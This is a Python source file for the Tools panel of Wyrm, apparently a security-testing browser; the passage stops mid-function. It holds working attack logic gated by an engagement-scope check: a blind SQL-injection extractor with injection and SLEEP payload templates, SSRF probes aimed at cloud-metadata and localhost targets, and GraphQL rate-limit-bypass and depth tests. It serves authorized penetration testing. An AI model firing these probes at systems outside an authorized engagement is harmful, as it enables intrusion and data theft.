#------------------------------------------------------------------------------
# Wyrm — wyrm/panels/tools.py
# Part of Wyrm, the privacy & security browser by ByKh R&D Group (https://bykh.org)
# Copyright (c) 2023-present ByKh R&D Group. Licensed under the MIT License (see LICENSE).
# Authors: Oda, Kwan, Kim, Lida, Naly, Buri
#------------------------------------------------------------------------------
"""Security panel → Tools: Decoder, JWT, Hash, Repeater, Match & Replace, Comparer, Sequencer, AI Triage."""
from __future__ import annotations

import json
import secrets
from html import escape
from urllib.parse import quote, urlparse

from PySide6.QtCore import QTimer, Qt
from PySide6.QtGui import QGuiApplication, QKeySequence, QShortcut, QTextOption
from PySide6.QtWidgets import QButtonGroup, QCheckBox, QComboBox, QFileDialog, QFrame, QHBoxLayout, QLabel, QLineEdit, QMenu, QMessageBox, QPlainTextEdit, QPushButton, QScrollArea, QSpinBox, QSplitter, QStackedWidget, QTabBar, QTextBrowser, QToolButton, QTreeWidget, QTreeWidgetItem, QVBoxLayout, QWidget

# split_request / compose_request are shared (also used by Intruder and the Proxy intercept editor).
from .common import BodyHighlighter, RawRequestHighlighter, _format_response, _pane, compose_request, mono, split_request
from ..security import apiauthz, graphql as gql, reqexport, tools
from ..security import apispec, bola, cachedeception, cachepoison, cors, csrf, deser, desync, exploit, exploitmatch
from ..security import filechain, hostheader, nosql, openredirect, secsearch, smuggle, spray, ssti, xxe
from ..widgets import SkeletonOverlay


class _Cancelled(Exception):
    """Raised inside an exploit oracle when the user presses Stop, to unwind the extraction loop."""


# =================================================================== Tools
class ToolsTab(QWidget):
    def __init__(self, win):
        super().__init__()
        self.win = win
        self._confirmed_hosts: set[str] = set()  # out-of-scope hosts the user already OK'd in the Repeater
        self._exp_cancel = False   # Exploit worker's Stop flag — set here too so the worker is safe even if the
        #                            Exploit page (built lazily) hasn't been opened yet
        v = QVBoxLayout(self)
        v.setContentsMargins(0, 0, 0, 0)
        v.setSpacing(6)
        from .toolnav import SUBTOOLS, subtool_groups
        self._chips: dict[str, QPushButton] = {}     # tool name -> its sidebar row button
        self._chip_group = QButtonGroup(self)
        self._chip_group.setExclusive(True)
        self._stack = QStackedWidget()
        self._tool_names = []
        # Sub-tool pages are built lazily (on first selection), not all up front: each is an on-demand request
        # crafter with no background work, so building only the one in view keeps panel/window startup light
        # (12 heavy editor pages per window was a measurable share of open-panel / new-window time). The live
        # Match & Replace rules live in win.rules, consulted by the proxy regardless of whether the tab is built.
        self._builders = {}
        self._built: set[str] = set()
        for name, builder in (("Repeater", self._repeater), ("Decoder", self._decoder), ("JWT", self._jwt),
                              ("Hash", self._hash), ("Comparer", self._comparer), ("Sequencer", self._sequencer),
                              ("GraphQL", self._graphql), ("API Authz", self._apiauthz),
                              ("Smuggle", self._smuggle), ("Cache Poison", self._cachepoison),
                              ("Cache Deception", self._cachedeception), ("Host Header", self._hostheader),
                              ("CORS", self._cors),
                              ("Deserialize", self._deser), ("File → RCE", self._filechain),
                              ("SSTI", self._ssti), ("XXE", self._xxe), ("NoSQL", self._nosql),
                              ("Open Redirect", self._openredir),
                              ("CSRF", self._csrf),
                              ("CVE Exploits", self._cveexp), ("Password Spray", self._spray),
                              ("Match & Replace", self._rewrite),
                              ("Exploit", self._exploit), ("AI Triage", self._triage)):
            self._builders[name] = builder
            self._stack.addWidget(QWidget())   # placeholder; the real page replaces it on first _ensure_tool
            self._tool_names.append(name)
        # Burp-style vertical tool sidebar: a scannable grouped list down the left, the selected tool's page on
        # the right. Scales to any number of tools (the old single chip row wrapped and overflowed at ~20 tools).
        # Grouping comes from toolnav.subtool_groups(), which also appends any tool missing from a group so a new
        # one is never hidden. Rows are plain QPushButtons, so selection/lazy-build below are unchanged.
        side = QWidget(objectName="ToolSidebar")
        sv = QVBoxLayout(side)
        sv.setContentsMargins(6, 6, 6, 6)
        sv.setSpacing(2)
        for gi, (caption, names) in enumerate(subtool_groups("Tools", self._tool_names)):
            lbl = QLabel(caption, objectName="ToolGroup")
            if gi:
                lbl.setProperty("spaced", True)   # a little breathing room above every group after the first
            sv.addWidget(lbl)
            for name in names:
                b = QPushButton(name.replace("&", "&&"), objectName="ToolRow")
                b.setCheckable(True)
                b.setCursor(Qt.CursorShape.PointingHandCursor)
                b.setToolTip(SUBTOOLS["Tools"].get(name, ("",))[0])
                b.clicked.connect(lambda _c=False, n=name: self._select_tool(n))
                self._chip_group.addButton(b)
                self._chips[name] = b
                sv.addWidget(b)
        sv.addStretch(1)
        scroll = QScrollArea(objectName="ToolSidebarScroll")
        scroll.setWidget(side)
        scroll.setWidgetResizable(True)
        scroll.setFrameShape(QFrame.Shape.NoFrame)
        scroll.setHorizontalScrollBarPolicy(Qt.ScrollBarPolicy.ScrollBarAlwaysOff)
        scroll.setMinimumWidth(132)
        scroll.setMaximumWidth(280)
        self._tool_scroll = scroll
        split = QSplitter(Qt.Orientation.Horizontal, objectName="ToolSplit")
        split.setChildrenCollapsible(False)
        split.setHandleWidth(1)
        split.addWidget(scroll)
        split.addWidget(self._stack)
        split.setStretchFactor(0, 0)
        split.setStretchFactor(1, 1)
        self._tool_split = split
        v.addWidget(split, 1)
        settings = getattr(win, "settings", None)
        # restore the sidebar width the user last dragged to (clamped to the allowed range)
        want = settings.value("tools/sidebar_w", 172, type=int) if settings is not None else 172
        split.setSizes([max(132, min(280, int(want or 172))), 680])
        if settings is not None:
            split.splitterMoved.connect(lambda *_: settings.setValue("tools/sidebar_w", split.sizes()[0]))
        last = settings.value("tools/last", "Repeater") if settings is not None else "Repeater"
        self._select_tool(last if last in self._tool_names else "Repeater", remember=False)

    def current_tool(self) -> str:
        """Name of the sub-tool in view (Repeater, Decoder…), for the panel's "?" docs link."""
        i = self._stack.currentIndex()
        return self._tool_names[i] if 0 <= i < len(self._tool_names) else ""

    def _ensure_tool(self, name):
        """Build a sub-tool's page the first time it's needed (lazy construction). Swaps the real widget in
        for its placeholder at the same stack index so _tool_names indices stay valid."""
        if name in self._built or name not in self._builders:
            return
        idx = self._tool_names.index(name)
        real = self._builders[name]()
        self._stack.insertWidget(idx, real)          # real takes idx; the placeholder shifts to idx+1
        ph = self._stack.widget(idx + 1)
        self._stack.removeWidget(ph)
        ph.deleteLater()
        self._built.add(name)

    def _select_tool(self, name, remember=True):
        if name not in self._tool_names:
            return
        self._ensure_tool(name)
        self._stack.setCurrentIndex(self._tool_names.index(name))
        self._chips[name].setChecked(True)
        sc = getattr(self, "_tool_scroll", None)
        if sc is not None:
            sc.ensureWidgetVisible(self._chips[name])   # scroll the sidebar so the active tool is in view
        settings = getattr(self.win, "settings", None)
        if remember and settings is not None:
            settings.setValue("tools/last", name)   # reopen on the sub-tool used last

    def send_to_decoder(self, text: str):
        """Open the Decoder with `text` filled in and smart-decoded (used by the page's 'Decode selection')."""
        self._select_tool("Decoder")
        self.d_in.setPlainText(text or "")
        self._smart()
        self.win.security.show_tab("Tools")

    def send_to_hash(self, text: str):
        """Open the Hash tool with `text` filled in (identify a hash / hash the text)."""
        self._select_tool("Hash")
        self.h_in.setText((text or "").strip())
        self.win.security.show_tab("Tools")

    # ---------------------------------------------------------------- AI Triage (scope-gated, HITL)
    def _triage(self):
        w = QWidget()
        v = QVBoxLayout(w)
        self.tr_scope = QLabel("")
        self.tr_scope.setObjectName("Muted")
        self.tr_scope.setWordWrap(True)
        v.addWidget(self.tr_scope)
        self.tr_in = mono(QPlainTextEdit())
        self.tr_in.setPlaceholderText("Paste an HTTP request/response pair, API schema, or source code to triage…")
        v.addWidget(self.tr_in, 1)
        row = QHBoxLayout()
        b_load = QPushButton("Load last Repeater request")
        b_load.setToolTip("Copy the request currently open in the Repeater into the box above")
        b_load.clicked.connect(lambda: self.tr_in.setPlainText(
            (lambda m, u, h, b: f"{m} {u}\n{h}\n\n{b}")(*self._r_live())))
        self.tr_go = QPushButton("Analyze (non-destructive)")
        self.tr_go.setObjectName("Primary")
        self.tr_go.setToolTip("Ask the configured AI model to triage this input — reads only, sends no requests")
        self.tr_go.clicked.connect(self._do_triage)
        row.addWidget(b_load)
        row.addStretch(1)
        row.addWidget(self.tr_go)
        v.addLayout(row)
        self.tr_out = QTextBrowser()
        self.tr_out.setOpenLinks(False)
        v.addWidget(self.tr_out, 1)
        self.tr_busy = SkeletonOverlay(self.tr_out)
        return w

    def _do_triage(self):
        from ..security import triage
        eng = self.win.engagement
        scope = ", ".join(eng.scope) if eng and eng.scope else ""
        self.tr_scope.setText(f"Authorized scope: <b>{escape(scope) or 'none set — set an engagement scope first'}</b> · "
                              "analysis only, no requests are sent, benign verification steps only.")
        from ..security import aiproviders
        cfg = aiproviders.config_from_settings(self.win.settings)
        try:
            aiproviders.validate(cfg)
        except aiproviders.AIError as e:
            self.tr_out.setHtml(f"<p>{escape(e.reason)}</p><p style='color:#8d8d8d'>Any provider works — Claude, "
                                "OpenAI, Gemini, OpenRouter, a local Ollama/LM Studio model or any OpenAI-compatible "
                                "endpoint: <b>Settings → AI model</b>.</p>")
            return
        self.tr_scope.setText(self.tr_scope.text() + f" · Model: <b>{escape(cfg.label())}</b>")
        content = self.tr_in.toPlainText()
        self.tr_go.setEnabled(False)
        self.tr_busy.start("Analyzing…")

        def done(ok, r):
            self.tr_go.setEnabled(True)
            self.tr_busy.stop()
            if ok:
                self.tr_out.setHtml("<pre style='white-space:pre-wrap'>" + escape(r) + "</pre>")
            else:
                status = getattr(r, "status", None)
                head = (f"HTTP {status}" if status else "Couldn't reach the AI endpoint") if status is not None \
                    else "Triage failed"
                reason = getattr(r, "reason", None) or str(r) or type(r).__name__
                self.tr_out.setHtml(f"<p style='color:#da1e28'><b>{escape(head)}</b> — {escape(reason)}</p>"
                                    "<p style='color:#8d8d8d'>Check Settings → AI model (Test connection).</p>")
        self.win.runner.run(lambda: triage.triage_with(cfg, content, scope), done)

    # ---------------------------------------------------------------- Exploit (proof-of-impact, scope-gated)
    def _exploit(self):
        from ..security import exploit
        w = QWidget()
        v = QVBoxLayout(w)
        v.setSpacing(6)
        # Authorization box — the legal notice + an explicit per-engagement confirmation gate.
        box = QWidget(objectName="ExploitGate")
        box.setStyleSheet("#ExploitGate{border:1px solid #da1e28;border-radius:6px;"
                          "background:rgba(218,30,40,0.06);} #ExploitGate QLabel{background:transparent;}")
        bv = QVBoxLayout(box)
        bv.setContentsMargins(10, 8, 10, 8)
        notice = QLabel("⚠ " + exploit.LEGAL_NOTICE)
        notice.setWordWrap(True)
        bv.addWidget(notice)
        self.exp_scope = QLabel("")
        self.exp_scope.setWordWrap(True)
        self.exp_scope.setObjectName("Muted")
        bv.addWidget(self.exp_scope)
        self.exp_ok = QCheckBox("I am authorized to test this target in the current engagement")
        self.exp_ok.toggled.connect(self._exp_sync)
        bv.addWidget(self.exp_ok)
        v.addWidget(box)

        top = QHBoxLayout()
        top.addWidget(QLabel("Proof"))
        self.exp_mode = QComboBox()
        self.exp_mode.addItems(["SQLi — blind data extraction", "SSRF — prove internal reach"])
        self.exp_mode.currentIndexChanged.connect(lambda i: self.exp_stack.setCurrentIndex(i))
        top.addWidget(self.exp_mode)
        use = QPushButton("Use current page")
        use.setToolTip("Fill the URL below from the page open in the active browser tab")
        use.clicked.connect(self._exp_use_current)
        top.addWidget(use)
        top.addStretch(1)
        v.addLayout(top)

        # Shared request template — mark the injection/target point with § .
        self.exp_method = QComboBox()
        self.exp_method.addItems(["GET", "POST", "PUT", "PATCH", "DELETE"])
        self.exp_method.setEditable(True)
        self.exp_url = mono(QLineEdit())
        self.exp_url.setPlaceholderText("https://target/item?id=§   — put § where the payload goes")
        self.exp_url.textChanged.connect(lambda _t: self._exp_sync())
        r1 = QHBoxLayout()
        r1.addWidget(self.exp_method)
        r1.addWidget(self.exp_url, 1)
        v.addLayout(r1)
        self.exp_headers = mono(QPlainTextEdit())
        self.exp_headers.setPlaceholderText("Header: value (one per line) — § may appear here too")
        self.exp_headers.setMaximumHeight(60)
        v.addWidget(self.exp_headers)
        self.exp_body = mono(QPlainTextEdit())
        self.exp_body.setPlaceholderText("Request body — § may appear here too (e.g. a POST parameter)")
        self.exp_body.setMaximumHeight(60)
        v.addWidget(self.exp_body)

        self.exp_stack = QStackedWidget()
        self.exp_stack.addWidget(self._exp_sqli_cfg())
        self.exp_stack.addWidget(self._exp_ssrf_cfg())
        v.addWidget(self.exp_stack)

        run = QHBoxLayout()
        self.exp_run = QPushButton("Run proof")
        self.exp_run.setObjectName("Primary")
        self.exp_run.setToolTip("Send the benign proof-of-impact probes against the §-marked point (scope-gated)")
        self.exp_run.clicked.connect(self._exp_run)
        self.exp_stop = QPushButton("Stop")
        self.exp_stop.setEnabled(False)
        self.exp_stop.setToolTip("Stop the running proof")
        self.exp_stop.clicked.connect(lambda: setattr(self, "_exp_cancel", True))
        self.exp_add = QPushButton("Add to findings")
        self.exp_add.setEnabled(False)
        self.exp_add.setToolTip("Record this proven result as a finding in the report")
        self.exp_add.clicked.connect(self._exp_add_finding)
        run.addWidget(self.exp_run)
        run.addWidget(self.exp_stop)
        run.addStretch(1)
        run.addWidget(self.exp_add)
        v.addLayout(run)
        self.exp_out = QTextBrowser()
        self.exp_out.setOpenLinks(False)
        v.addWidget(self.exp_out, 1)
        self.exp_busy = SkeletonOverlay(self.exp_out)
        self._exp_cancel = False
        self._exp_result = None
        self._exp_sync()
        return w

    def _exp_sqli_cfg(self):
        from ..security import exploit
        w = QWidget()
        g = QVBoxLayout(w)
        g.setContentsMargins(0, 0, 0, 0)
        row = QHBoxLayout()
        row.addWidget(QLabel("DBMS"))
        self.exp_dbms = QComboBox()
        self.exp_dbms.addItems(list(exploit.SQLI_DBMS.keys()))
        row.addWidget(self.exp_dbms)
        row.addWidget(QLabel("Extract"))
        self.exp_what = QComboBox()
        self.exp_what.addItems(["banner", "user", "db"])
        row.addWidget(self.exp_what)
        row.addStretch(1)
        g.addLayout(row)
        self.exp_inj = mono(QLineEdit("' AND {cond}-- -"))
        self.exp_inj.setToolTip("Injection template; {cond} is replaced with the boolean oracle expression. "
                                "For time-based, use e.g.  ' AND IF({cond},SLEEP(2),0)-- -")
        g.addWidget(self.exp_inj)
        orc = QHBoxLayout()
        orc.addWidget(QLabel("TRUE when response"))
        self.exp_orc = QComboBox()
        self.exp_orc.addItems(["contains text", "status is", "slower than (ms)"])
        orc.addWidget(self.exp_orc)
        self.exp_orc_val = mono(QLineEdit())
        self.exp_orc_val.setPlaceholderText("marker text / 200 / 1500")
        orc.addWidget(self.exp_orc_val, 1)
        g.addLayout(orc)
        hint = QLabel("Encodes the payload for the URL automatically. Recovers a read-only value "
                      "(version/user/db) one character at a time — proof, not mass data.")
        hint.setObjectName("Muted")
        hint.setWordWrap(True)
        g.addWidget(hint)
        self.exp_enc = QCheckBox("URL-encode the payload")
        self.exp_enc.setChecked(True)
        g.addWidget(self.exp_enc)
        return w

    def _exp_ssrf_cfg(self):
        w = QWidget()
        g = QVBoxLayout(w)
        g.setContentsMargins(0, 0, 0, 0)
        self.exp_oob = mono(QLineEdit())
        self.exp_oob.setPlaceholderText("OOB canary URL (optional) — copy one from the OOB Interactions tab")
        g.addWidget(self.exp_oob)
        hint = QLabel("Points a confirmed SSRF at an out-of-band canary and at cloud-metadata / localhost "
                      "targets, then reports which answered — proof the server reaches internal networks. "
                      "Put § where the URL goes in the request above.")
        hint.setObjectName("Muted")
        hint.setWordWrap(True)
        g.addWidget(hint)
        return w

    def _exp_host(self) -> str:
        return urlparse(self.exp_url.text().strip()).hostname or ""

    def _exp_sync(self):
        """Keep the authorization state and Run button in step with scope + the confirmation checkbox."""
        from ..security import exploit
        host = self._exp_host()
        allowed, reason = exploit.authorize(getattr(self.win, "engagement", None), host)
        if allowed:
            self.exp_scope.setText(f"✓ “{host}” is in scope. Proof will be recorded.")
        else:
            self.exp_scope.setText("⛔ " + reason)
        self.exp_run.setEnabled(bool(allowed and self.exp_ok.isChecked()))

    def _exp_use_current(self):
        view = self.win.current_view()
        url = view.url().toString() if view else ""
        if url.startswith(("http://", "https://")):
            self.exp_url.setText(url)

    def _exp_oracle(self, cfg, cond: str):
        """Issue one injected request and return the boolean the oracle reports. Raises _Cancelled on Stop."""
        if self._exp_cancel:
            raise _Cancelled()
        payload = cfg["inj"].replace("{cond}", cond)
        if cfg["enc"]:
            payload = quote(payload, safe="")
        marker = "§"
        url = cfg["url"].replace(marker, payload)
        headers = cfg["headers"].replace(marker, payload)
        body = cfg["body"].replace(marker, payload)
        cfg["count"][0] += 1
        r = tools.timed_request(cfg["method"], url, tools.parse_headers(headers), body,
                                cfg["proxies"], cfg["verify"])
        kind, val = cfg["orc_kind"], cfg["orc_val"]
        if kind == "contains text":
            return val in r["body"]
        if kind == "status is":
            return str(r["status"]) == val.strip()
        return r["ms"] > float(val or "0")   # slower than (ms) — time-based

    def _exp_run(self):
        from ..security import exploit
        host = self._exp_host()
        allowed, reason = exploit.authorize(getattr(self.win, "engagement", None), host)
        if not (allowed and self.exp_ok.isChecked()):
            QMessageBox.warning(self, "Not authorized", reason or "Tick the authorization box first.")
            return
        mode = self.exp_mode.currentIndex()
        cfg = {"method": self.exp_method.currentText(), "url": self.exp_url.text().strip(),
               "headers": self.exp_headers.toPlainText(), "body": self.exp_body.toPlainText(),
               "proxies": self.win.proxies(), "verify": self.win.verify_tls(), "count": [0]}
        if "§" not in (cfg["url"] + cfg["headers"] + cfg["body"]):
            QMessageBox.warning(self, "No injection point", "Mark where the payload goes with § in the URL, "
                                "headers or body.")
            return
        self._exp_cancel = False
        self._exp_result = None
        self.exp_add.setEnabled(False)
        self.exp_run.setEnabled(False)
        self.exp_stop.setEnabled(True)
        self.exp_busy.start("Running proof — sending probes…")
        if mode == 0:
            cfg.update(dbms=self.exp_dbms.currentText(), what=self.exp_what.currentText(),
                       inj=self.exp_inj.text(), enc=self.exp_enc.isChecked(),
                       orc_kind=self.exp_orc.currentText(), orc_val=self.exp_orc_val.text())
            self.win.runner.run(lambda: self._exp_sqli_work(cfg), self._exp_done)
        else:
            cfg.update(oob=self.exp_oob.text().strip())
            self.win.runner.run(lambda: self._exp_ssrf_work(cfg), self._exp_done)

    def _exp_sqli_work(self, cfg) -> dict:
        from ..security import exploit
        d = exploit.SQLI_DBMS[cfg["dbms"]]
        expr = exploit.sqli_probe_expr(cfg["dbms"], cfg["what"])
        length_expr = d["length"].format(expr=expr)
        # Calibrate: the oracle must tell a true condition from a false one, or extraction is meaningless.
        if not self._exp_oracle(cfg, "1=1") or self._exp_oracle(cfg, "1=2"):
            return {"ok": False, "title": "SQLi proof",
                    "evidence": "The oracle could not tell a TRUE condition (1=1) from a FALSE one (1=2). "
                                "Check the injection point (§), the injection template, and the TRUE-when rule.",
                    "count": cfg["count"][0]}
        length_gt = lambda n: self._exp_oracle(cfg, f"{length_expr}>{n}")
        code_gt = lambda i, v: self._exp_oracle(cfg, f"{d['asc'].format(expr=expr, i=i)}>{v}")
        value = exploit.recover_string(length_gt, code_gt, max_len=64)
        ev = (f"Blind SQL injection confirmed and {cfg['what']} extracted read-only from the {cfg['dbms']} "
              f"database:\n\n    {cfg['what']} = {value!r}\n\nvia {cfg['count'][0]} boolean probes "
              f"(template: {cfg['inj']}). This is proof of impact — no data was altered or dumped at scale.")
        return {"ok": bool(value), "title": f"SQL injection — {cfg['what']} extracted ({cfg['dbms']})",
                "evidence": ev, "data": {"value": value, "dbms": cfg["dbms"], "what": cfg["what"]},
                "severity": "high", "count": cfg["count"][0], "url": cfg["url"]}

    def _exp_ssrf_work(self, cfg) -> dict:
        from ..security import exploit
        rows, reached = [], []
        for t in exploit.ssrf_proof_targets(cfg["oob"] or None):
            if self._exp_cancel:
                break
            tgt = quote(t["url"], safe="") if cfg.get("enc", True) else t["url"]
            url = cfg["url"].replace("§", tgt)
            headers = cfg["headers"].replace("§", tgt)
            body = cfg["body"].replace("§", tgt)
            cfg["count"][0] += 1
            try:
                r = tools.timed_request(cfg["method"], url, tools.parse_headers(headers), body,
                                        cfg["proxies"], cfg["verify"])
                hit = r["status"] == 200 and r["len"] > 0
                rows.append(f"{'✓' if hit else '·'} {t['name']}: HTTP {r['status']}, {r['len']} bytes, "
                            f"{int(r['ms'])} ms — {t['impact']}")
                if hit:
                    reached.append(t["name"])
            except Exception as e:  # noqa: BLE001
                rows.append(f"· {t['name']}: no response ({e}) — {t['impact']}")
        oob_note = ("\n\nAlso check the OOB Interactions tab: a hit on the canary proves SSRF even with no "
                    "response shown." if cfg["oob"] else "")
        ev = ("SSRF proof — the server was asked to fetch internal targets:\n\n  " + "\n  ".join(rows)
              + oob_note)
        return {"ok": bool(reached), "title": "SSRF — internal target reached" if reached else "SSRF proof attempt",
                "evidence": ev, "data": {"reached": reached}, "severity": "high",
                "count": cfg["count"][0], "url": cfg["url"]}

    def _exp_done(self, ok, res):
        self.exp_busy.stop()
        self.exp_stop.setEnabled(False)
        self._exp_sync()
        if not ok:
            if isinstance(res, _Cancelled):
                self.exp_out.setHtml("<p style='color:#8d8d8d'>Stopped.</p>")
            else:
                self.exp_out.setHtml(f"<pre style='color:#da1e28'>Error: {escape(str(res))}</pre>")
            return
        self._exp_result = res
        col = "#24a148" if res["ok"] else "#8d8d8d"
        head = "✓ Proven" if res["ok"] else "Not proven"
        self.exp_out.setHtml(
            f"<p style='color:{col}'><b>{head}</b> — {escape(res['title'])} "
            f"<span style='color:#8d8d8d'>({res.get('count', 0)} requests)</span></p>"
            f"<pre style='white-space:pre-wrap'>{escape(res['evidence'])}</pre>")
        self.exp_add.setEnabled(bool(res["ok"]))

    def _exp_add_finding(self):
        res = self._exp_result
        if not res:
            return
        self.win.add_finding_dialog(title=res["title"], severity=res.get("severity", "high"),
                                    url=res.get("url", ""),
                                    description="Confirmed by Wyrm's proof-of-impact exploitation (scope-gated).",
                                    evidence=res["evidence"])

    # ---------------------------------------------------------------- Comparer
    def _comparer(self):
        w = QWidget()
        v = QVBoxLayout(w)
        v.addWidget(QLabel("Diff two requests/responses word-by-word (paste or send from Repeater/Traffic)."))
        split = QSplitter(Qt.Orientation.Horizontal)
        self.cmp_a = mono(QPlainTextEdit())
        self.cmp_a.setPlaceholderText("A")
        self.cmp_b = mono(QPlainTextEdit())
        self.cmp_b.setPlaceholderText("B")
        split.addWidget(self.cmp_a)
        split.addWidget(self.cmp_b)
        v.addWidget(split, 1)
        row = QHBoxLayout()
        b = QPushButton("Compare")
        b.setObjectName("Primary")
        b.setToolTip("Diff the two sides and highlight what changed")
        b.clicked.connect(self._do_compare)
        row.addWidget(b)
        row.addWidget(QLabel("View"))
        self.cmp_mode = QComboBox()
        self.cmp_mode.addItems(["Side by side (lines)", "Inline (words)"])
        self.cmp_mode.currentIndexChanged.connect(lambda _i: self._do_compare())
        row.addWidget(self.cmp_mode)
        row.addStretch(1)
        v.addLayout(row)
        self.cmp_out = QTextBrowser()
        v.addWidget(self.cmp_out, 1)
        return w

    _DEL_BG = "rgba(218,30,40,.28)"
    _INS_BG = "rgba(36,161,72,.28)"

    def _do_compare(self):
        a, b = self.cmp_a.toPlainText(), self.cmp_b.toPlainText()
        st = tools.diff_stats(a, b)
        head = (f"<p style='color:#8d8d8d;margin:0 0 6px'>Similarity {st['ratio']}% · "
                f"A {st['len_a']} chars · B {st['len_b']} chars</p>")
        if self.cmp_mode.currentIndex() == 0:
            self.cmp_out.setHtml(head + self._side_by_side_html(a, b))
        else:
            self.cmp_out.setHtml(head + self._inline_html(a, b))

    def _inline_html(self, a, b):
        parts = ["<pre style='white-space:pre-wrap;margin:0'>"]
        for op, text in tools.word_diff(a, b):
            t = escape(text)
            if op == "equal":
                parts.append(t)
            elif op == "insert":
                parts.append(f"<span style='background:{self._INS_BG}'>{t}</span>")
            else:  # delete
                parts.append(f"<span style='background:{self._DEL_BG};text-decoration:line-through'>{t}</span>")
        parts.append("</pre>")
        return "".join(parts)

    def _side_by_side_html(self, a, b):
        def cell(no, text, bg):
            n = "" if no is None else str(no)
            body = "" if text is None else escape(text).replace(" ", "&nbsp;")
            style = f"background:{bg};" if bg else ""
            return (f"<td style='color:#8d8d8d;text-align:right;padding:0 6px;user-select:none'>{n}</td>"
                    f"<td style='{style}white-space:pre-wrap;padding:0 6px;width:50%'>{body}</td>")
        rows = ["<table style='border-collapse:collapse;width:100%;font-family:monospace;font-size:12.5px'>"]
        bg = {"delete": (self._DEL_BG, ""), "insert": ("", self._INS_BG),
              "replace": (self._DEL_BG, self._INS_BG), "equal": ("", "")}
        for r in tools.line_diff(a, b):
            lb, rb = bg[r["kind"]]
            rows.append("<tr>" + cell(r["lno_a"], r["left"], lb) + cell(r["lno_b"], r["right"], rb) + "</tr>")
        rows.append("</table>")
        return "".join(rows)

    # ---------------------------------------------------------------- Sequencer
    def _sequencer(self):
        w = QWidget()
        v = QVBoxLayout(w)
        v.addWidget(QLabel("Assess the randomness of session / CSRF / reset tokens. Paste tokens, one per line."))
        self.seq_in = mono(QPlainTextEdit())
        self.seq_in.setPlaceholderText("one token per line…")
        v.addWidget(self.seq_in, 1)
        b = QPushButton("Analyze randomness")
        b.setObjectName("Primary")
        b.setToolTip("Estimate the entropy / predictability of the pasted tokens")
        b.clicked.connect(self._do_sequence)
        v.addWidget(b)
        self.seq_out = QTextBrowser()
        v.addWidget(self.seq_out, 1)
        return w

    def _do_sequence(self):
        r = tools.analyze_tokens(self.seq_in.toPlainText().splitlines())
        if r.get("error"):
            self.seq_out.setHtml(f"<p style='color:#da1e28'>{escape(r['error'])}</p>")
            return
        vq = r["quality_pct"]
        color = "#24a148" if vq >= 85 else "#ff832b" if vq >= 60 else "#da1e28"
        self.seq_out.setHtml(
            f"<p style='font-size:15px;color:{color};font-weight:600'>{escape(r['verdict'])}</p>"
            f"<p><b>{r['entropy_bits']} bits</b> of entropy (of ~{r['max_bits']} max) · quality {vq}%</p>"
            f"<p class='meta' style='color:#8d8d8d'>{r['count']} tokens · {r['duplicates']} duplicates · "
            f"length {r['common_length']}{'' if r['length_consistent'] else ' (varies)'} · "
            f"charset {r['charset_size']} chars</p>"
            f"<p class='meta' style='color:#8d8d8d'>Per-character entropy (bits): {escape(str(r['pos_entropy']))}</p>")

    # ---------------------------------------------------------------- GraphQL toolkit
    def _graphql(self):
        w = QWidget()
        v = QVBoxLayout(w)
        info = QLabel("Assess a <b>GraphQL</b> endpoint: dump the schema via introspection, recover field names "
                      "from error suggestions when introspection is off, prove batching/alias amplification "
                      "(rate-limit bypass), test for CSRF (operations over GET), and check for a missing "
                      "query-depth / complexity limit (DoS). In-scope targets only.")
        info.setWordWrap(True)
        info.setObjectName("Muted")
        v.addWidget(info)
        urow = QHBoxLayout()
        urow.addWidget(QLabel("Endpoint"))
        self.gql_url = mono(QLineEdit())
        self.gql_url.setPlaceholderText("https://target/graphql")
        urow.addWidget(self.gql_url, 1)
        v.addLayout(urow)

        brow = QHBoxLayout()
        b_intro = QPushButton("Introspect schema")
        b_intro.setToolTip("Send the introspection query and summarise the exposed schema (or confirm it's disabled)")
        b_intro.clicked.connect(self._gql_introspect)
        b_suggest = QPushButton("Suggest fields")
        b_suggest.setToolTip("Ask for a non-existent field and recover real names from the server's "
                             "'Did you mean …' suggestions — works even when introspection is off")
        b_suggest.clicked.connect(self._gql_suggest)
        brow.addWidget(b_intro)
        brow.addWidget(b_suggest)
        brow.addStretch(1)
        v.addLayout(brow)

        v.addWidget(QLabel("Operation (for Amplify / CSRF) — a full query like <code>{ me { id } }</code>, "
                           "or a bare field like <code>login(code:\"0000\")</code> for alias amplification"))
        self.gql_op = mono(QPlainTextEdit())
        self.gql_op.setPlainText("{ __typename }")
        self.gql_op.setMaximumHeight(70)
        v.addWidget(self.gql_op)

        arow = QHBoxLayout()
        b_amp = QPushButton("Amplify")
        b_amp.setToolTip("Run the operation many times in ONE request (JSON-array batch, or aliases for a bare "
                         "field) — proof that per-request rate limits can be bypassed")
        b_amp.clicked.connect(self._gql_amplify)
        arow.addWidget(b_amp)
        arow.addWidget(QLabel("×"))
        self.gql_count = QSpinBox()
        self.gql_count.setRange(2, 1000)
        self.gql_count.setValue(20)
        self.gql_count.setToolTip("How many copies to run in the single amplified request")
        arow.addWidget(self.gql_count)
        b_csrf = QPushButton("CSRF test")
        b_csrf.setToolTip("Send the operation over GET (query string) — if it executes, state-changing "
                          "mutations can be triggered cross-site with no CSRF token")
        b_csrf.clicked.connect(self._gql_csrf)
        arow.addWidget(b_csrf)
        arow.addStretch(1)
        v.addLayout(arow)

        drow = QHBoxLayout()
        b_cost = QPushButton("Analyze cost")
        b_cost.setToolTip("Statically measure the operation above — nesting depth, selections and alias "
                          "fan-out — and flag a potentially expensive query (no request sent)")
        b_cost.clicked.connect(self._gql_cost)
        drow.addWidget(b_cost)
        b_probe = QPushButton("Depth probe")
        b_probe.setToolTip("Introspect first, then send ONE deeply-nested query on a self-referential field "
                           "to check whether the server enforces a depth / complexity limit")
        b_probe.clicked.connect(self._gql_depth_probe)
        drow.addWidget(b_probe)
        drow.addWidget(QLabel("depth"))
        self.gql_depth = QSpinBox()
        self.gql_depth.setRange(2, 100)
        self.gql_depth.setValue(12)
        self.gql_depth.setToolTip("How deep the probe nests the cyclic field (clamped to 100)")
        drow.addWidget(self.gql_depth)
        drow.addStretch(1)
        v.addLayout(drow)

        self.gql_out = QTextBrowser()
        self.gql_out.setOpenLinks(False)
        v.addWidget(self.gql_out, 1)
        return w

    def _gql_guard(self, url: str) -> bool:
        """Scope gate: refuse an empty URL; confirm once before testing an out-of-scope host."""
        host = urlparse(url).hostname or ""
        if not host:
            self.win.toast("Enter the GraphQL endpoint URL first.", 3000)
            return False
        eng = self.win.engagement
        if eng and eng.scope and not eng.in_scope(host) and host not in self._confirmed_hosts:
            ok = QMessageBox.question(
                self, "Send to out-of-scope host?",
                f"<b>{host}</b> is not in the scope of engagement '{eng.name}'.\n\n"
